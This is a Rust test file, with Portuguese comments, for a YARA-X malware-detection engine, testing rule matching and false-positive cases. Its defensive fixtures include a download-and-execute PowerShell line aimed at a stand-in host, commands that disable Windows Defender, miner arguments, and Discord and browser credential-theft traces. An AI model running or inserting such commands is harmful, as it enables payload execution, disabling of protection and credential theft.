//! Área YARA — motor de regras YARA-X. Catálogo: docs/06-Qualidade/Catalogo-de-Testes.md
//! Regras e conteúdos sintéticos e inertes montados no teste.

mod common;

use std::time::Duration;

use cerberus::domain::budget::{Budget, Collected, ContentScanner, Expansion};
use cerberus::domain::contract::{Indicator, Subject};
use cerberus::engines::yara::RuleSet;
use cerberus::parsers::analyze_object;
use common::{DEFLATED, STORED, zip_of};

const RULES: &str = r#"
rule texto_suspeito { strings: $a = "marcador-suspeito" condition: $a }
rule texto_malicioso { meta: cerberus = "malicious" strings: $a = "marcador-malicioso" condition: $a }
"#;

fn rules(sources: &[&str]) -> Result<RuleSet, String> {
    let owned: Vec<(String, String)> = sources
        .iter()
        .enumerate()
        .map(|(i, s)| (format!("regras-{i}.yar"), s.to_string()))
        .collect();
    RuleSet::compile(&owned)
}

fn analyze_with(set: &RuleSet, bytes: &[u8]) -> Collected {
    let mut scanner = set.scanner(Duration::from_secs(10));
    let mut out = Collected::default();
    let mut expansion = Expansion {
        scanner: Some(&mut scanner as &mut dyn ContentScanner),
        ..Expansion::default()
    };
    analyze_object(
        Subject::new("s0", None, "t.bin"),
        "t.bin",
        bytes,
        0,
        &Budget::default(),
        &mut expansion,
        &mut out,
    );
    out
}

#[test]
fn t_yara_01_regras_casam_por_objeto_com_veredito_dos_metadados() {
    let set = rules(&[RULES]).unwrap();
    let entries = |method| {
        zip_of(&[
            ("leia.txt", b"nada aqui", method),
            ("payload.txt", b"xx marcador-malicioso xx", method),
        ])
    };
    // (caso, conteúdo, indicadores esperados por objeto em ordem)
    type Case<'a> = (&'a str, Vec<u8>, Vec<(&'a str, Vec<Indicator>)>);
    let cases: [Case; 5] = [
        (
            "sem-correspondencia",
            b"texto comum".to_vec(),
            vec![("s0", vec![])],
        ),
        (
            "regra-sem-veredito-e-suspeita",
            b"..marcador-suspeito..".to_vec(),
            vec![("s0", vec![Indicator::SuspiciousPattern])],
        ),
        (
            "metadado-cerberus-malicious",
            b"marcador-malicioso".to_vec(),
            vec![("s0", vec![Indicator::MaliciousPattern])],
        ),
        // Comprimida, a string só aparece no conteúdo expandido da entrada.
        (
            "entrada-comprimida-examinada",
            entries(DEFLATED),
            vec![
                ("s0", vec![]),
                ("s0/0", vec![]),
                ("s0/1", vec![Indicator::MaliciousPattern]),
            ],
        ),
        // Armazenada sem compressão, a string também é visível nos bytes do próprio ZIP.
        (
            "entrada-armazenada-casa-no-zip-e-na-entrada",
            entries(STORED),
            vec![
                ("s0", vec![Indicator::MaliciousPattern]),
                ("s0/0", vec![]),
                ("s0/1", vec![Indicator::MaliciousPattern]),
            ],
        ),
    ];
    for (name, bytes, expected) in cases {
        let out = analyze_with(&set, &bytes);
        let got: Vec<(&str, Vec<Indicator>)> = out
            .subjects
            .iter()
            .map(|s| {
                let indicators = out
                    .evidence
                    .iter()
                    .filter(|e| e.subject_id == s.subject_id)
                    .filter_map(|e| e.indicator)
                    .collect();
                (s.subject_id.as_str(), indicators)
            })
            .collect();
        assert_eq!(got, expected, "T-YARA-01/{name}");
        for s in &out.subjects {
            assert_eq!(
                s.scanned_by,
                [set.engine_id().to_string()],
                "T-YARA-01/{name}: {} sem motor registrado",
                s.subject_id
            );
        }
    }
    // Identificador muda com o conteúdo das regras e é estável para o mesmo conteúdo.
    assert_eq!(
        set.engine_id(),
        rules(&[RULES]).unwrap().engine_id(),
        "T-YARA-01/id-estavel"
    );
    assert_ne!(
        set.engine_id(),
        rules(&[RULES, "rule outra { condition: false }"])
            .unwrap()
            .engine_id(),
        "T-YARA-01/id-muda-com-regras"
    );
}

#[test]
fn t_yara_02_regras_invalidas_recusadas_e_casamentos_limitados() {
    // (caso, fontes, trecho esperado no erro)
    let cases: [(&str, Vec<&str>, &str); 3] = [
        (
            "sintaxe-invalida",
            vec!["rule quebrada { condition: "],
            "regras-0.yar",
        ),
        (
            "modulo-inexistente",
            vec![r#"import "nao_existe" rule r { condition: true }"#],
            "regras-0.yar",
        ),
        // Uma fonte válida não salva a outra: conjunto parcial daria cobertura falsa.
        (
            "uma-valida-uma-invalida",
            vec![RULES, "rule x { condition: nada }"],
            "regras-1.yar",
        ),
    ];
    for (name, sources, fragment) in cases {
        let Err(message) = rules(&sources) else {
            panic!("T-YARA-02/{name}: regras inválidas aceitas");
        };
        assert!(message.contains(fragment), "T-YARA-02/{name}: {message}");
    }

    // Muitas regras casando no mesmo objeto não inundam o relatório.
    let many: String = (0..80)
        .map(|i| format!("rule r{i} {{ condition: true }}\n"))
        .collect();
    let out = analyze_with(&rules(&[&many]).unwrap(), b"qualquer");
    assert_eq!(
        out.evidence.len(),
        64,
        "T-YARA-02/casamentos-limitados-por-objeto"
    );
}

const BASE_RULES: &str = include_str!("../rules/cerberus-base.yar");
const BASE_IDS: [&str; 13] = [
    "CRB_0001", "CRB_0002", "CRB_0003", "CRB_0004", "CRB_0005", "CRB_0006", "CRB_0007", "CRB_0008",
    "CRB_0009", "CRB_0010", "CRB_0011", "CRB_0012", "CRB_0013",
];

/// PE mínimo com a seção `.text` renomeada e `raw` bytes de dados a partir de 0x200.
fn pe_with_section(name: &[u8; 4], raw: &[u8]) -> Vec<u8> {
    let mut pe = common::minimal_pe64();
    pe.truncate(0x200);
    pe[common::SECTION..common::SECTION + 8].fill(0);
    pe[common::SECTION..common::SECTION + 4].copy_from_slice(name);
    common::put32(&mut pe, common::SECTION + 8, raw.len() as u32);
    common::put32(&mut pe, common::SECTION + 16, raw.len() as u32);
    pe.extend_from_slice(raw);
    pe
}

/// Bytes pseudoaleatórios determinísticos (entropia próxima de 8 bits por byte).
fn noise(len: usize) -> Vec<u8> {
    let mut x = 0x9E37_79B9_7F4A_7C15u64;
    (0..len)
        .map(|_| {
            x ^= x << 13;
            x ^= x >> 7;
            x ^= x << 17;
            (x >> 24) as u8
        })
        .collect()
}

#[test]
fn t_yara_03_pacote_base_casa_so_onde_deve() {
    let set = rules(&[BASE_RULES]).expect("pacote base compila");
    let mut pe_with_script = common::minimal_pe64();
    pe_with_script.extend_from_slice(
        b"powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA",
    );
    // (caso, conteúdo inerte, regras esperadas)
    type Case<'a> = (&'a str, Vec<u8>, Vec<&'a str>);
    let mut resource_only = pe_with_section(b".rsr", &noise(32 * 1024));
    // Seção só de dados lidos (sem execução), como nas DLLs de recursos do Windows.
    common::put32(&mut resource_only, common::SECTION + 36, 0x4000_0040);
    let mut dotnet = pe_with_section(b".tex", &noise(32 * 1024));
    // Diretório 14 (cabeçalho CLR) preenchido: assembly .NET x64, que não tem imports nativos.
    common::put32(&mut dotnet, common::OPT + 112 + 14 * 8, 0x1000);
    common::put32(&mut dotnet, common::OPT + 112 + 14 * 8 + 4, 0x48);
    let cases: [Case; 21] = [
        // Positivos: textos e PEs sintéticos com os traços de cada regra, sem funcionalidade.
        ("crb-0001-nota-de-resgate", b"YOUR FILES HAVE BEEN ENCRYPTED. Pay in Bitcoin to decrypt.".to_vec(), vec!["CRB_0001"]),
        ("crb-0002-powershell-codificado", b"powershell.exe -NoP -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA".to_vec(), vec!["CRB_0002"]),
        ("crb-0003-baixa-e-executa", b"$c=(New-Object Net.WebClient).DownloadString('http://exemplo.invalid/a'); IEX ($c)".to_vec(), vec!["CRB_0003"]),
        ("crb-0004-desativa-defender", b"Set-MpPreference -DisableRealtimeMonitoring $true".to_vec(), vec!["CRB_0004"]),
        ("crb-0004-politica-pelo-registro", br"reg add HKLM\SOFTWARE\Policies\Microsoft\Windows Defender /v DisableAntiSpyware /d 1".to_vec(), vec!["CRB_0004"]),
        ("crb-0005-minerador", b"--url stratum+tcp://pool.exemplo.invalid:3333 --donate-level 1".to_vec(), vec!["CRB_0005"]),
        ("crb-0006-ladrao-discord", br"path=%APPDATA%\discord\Local Storage\leveldb; post https://discord.com/api/webhooks/123456789012345678/abc".to_vec(), vec!["CRB_0006"]),
        ("crb-0007-dados-de-navegador", br"\Google\Chrome\User Data \Microsoft\Edge\User Data Login Data Local State CryptUnprotectData".to_vec(), vec!["CRB_0007"]),
        ("crb-0008-upx", pe_with_section(b"UPX0", &[0u8; 512]), vec!["CRB_0008"]),
        ("crb-0009-alta-entropia", pe_with_section(b".dat", &noise(32 * 1024)), vec!["CRB_0009"]),
        // Negativos: indicadores parciais ou em contexto legítimo.
        ("artigo-sobre-bitcoin", b"Guia: como o bitcoin funciona e por que decrypt importa.".to_vec(), vec![]),
        ("powershell-codificado-dentro-de-pe", pe_with_script, vec![]),
        ("download-sem-execucao", b"Invoke-WebRequest -Uri https://exemplo.invalid -OutFile a.zip".to_vec(), vec![]),
        ("pool-sem-minerador", b"stratum+tcp:// aparece num artigo".to_vec(), vec![]),
        ("discord-sem-webhook", br"discord Local Storage\leveldb (guia de limpeza de cache)".to_vec(), vec![]),
        ("um-navegador-so", br"\Google\Chrome\User Data Login Data Local State CryptUnprotectData".to_vec(), vec![]),
        ("pe-comum", common::minimal_pe64(), vec![]),
        ("pe-com-dados-zerados", pe_with_section(b".dat", &[0u8; 32 * 1024]), vec![]),
        // Falsos positivos do EXP-04, reproduzidos com conteúdo sintético.
        ("recurso-comprimido-nao-executavel", resource_only, vec![]),
        ("config-que-so-nomeia-a-politica", br#"{"Settings":["DisableAntiSpyware","TamperProtection"]}"#.to_vec(), vec![]),
        // Falso positivo do EXP-05 (corpus de mods): FrostySdk.dll, assembly .NET x64.
        ("assembly-dotnet-com-recursos-comprimidos", dotnet, vec![]),
    ];
    for (name, bytes, expected) in cases {
        let out = analyze_with(&set, &bytes);
        let got: Vec<&str> = BASE_IDS
            .iter()
            .copied()
            .filter(|id| out.evidence.iter().any(|e| e.description.contains(id)))
            .collect();
        assert_eq!(got, expected, "T-YARA-03/{name}");
        for e in out
            .evidence
            .iter()
            .filter(|e| e.origin.starts_with("yara-x:"))
        {
            let expected = if e.description.contains("CRB_0006") {
                Indicator::MaliciousPattern
            } else if e.description.contains("CRB_0008") || e.description.contains("CRB_0009") {
                Indicator::PackingPattern
            } else {
                Indicator::SuspiciousPattern
            };
            assert_eq!(e.indicator, Some(expected), "T-YARA-03/{name}: veredito");
            assert!(
                e.description.contains(": "),
                "T-YARA-03/{name}: descrição da regra"
            );
        }
    }
}

/// Regras do pacote base que casaram, na ordem de `BASE_IDS`.
fn base_hits(set: &RuleSet, bytes: &[u8]) -> Vec<&'static str> {
    let out = analyze_with(set, bytes);
    BASE_IDS
        .iter()
        .copied()
        .filter(|id| out.evidence.iter().any(|e| e.description.contains(id)))
        .collect()
}

#[test]
fn t_yara_04_regras_de_mods_dotnet_exigem_loader_e_combinacao() {
    let set = rules(&[BASE_RULES]).expect("pacote base compila");
    // Assemblies compilados por tools/gerar_fixtures_dotnet.ps1: sem ponto de entrada, nunca
    // executados, com domínios .invalid e caminhos inexistentes.
    macro_rules! fixture {
        ($name:literal) => {
            include_bytes!(concat!("fixtures/dotnet/", $name, ".dll")).as_slice()
        };
    }
    // (caso, assembly, regras esperadas)
    let cases: [(&str, &[u8], Vec<&str>); 8] = [
        (
            "crb-0010-baixa-e-executa",
            fixture!("mod_baixa_executa"),
            vec!["CRB_0010"],
        ),
        (
            "crb-0011-persistencia-run",
            fixture!("mod_persistencia"),
            vec!["CRB_0011"],
        ),
        (
            "crb-0012-credenciais-e-envio",
            fixture!("mod_credenciais"),
            vec!["CRB_0012"],
        ),
        (
            "crb-0013-powershell-oculto",
            fixture!("mod_shell_oculto"),
            vec!["CRB_0013"],
        ),
        // Negativos: mod que consulta versão, abre a página e grava configuração.
        ("mod-comum", fixture!("mod_benigno"), vec![]),
        // Mesmo código do CRB-0010 sem referência a carregador de mods.
        (
            "dotnet-sem-loader",
            fixture!("ferramenta_sem_loader"),
            vec![],
        ),
        ("stub-do-loader", fixture!("BepInEx"), vec![]),
        // Os mesmos traços como texto solto, fora de um assembly .NET.
        (
            "texto-com-os-tracos",
            b"BepInEx DownloadFile ProcessStartInfo atualizacao.exe".as_slice(),
            vec![],
        ),
    ];
    for (name, bytes, expected) in cases {
        assert_eq!(base_hits(&set, bytes), expected, "T-YARA-04/{name}");
    }
}
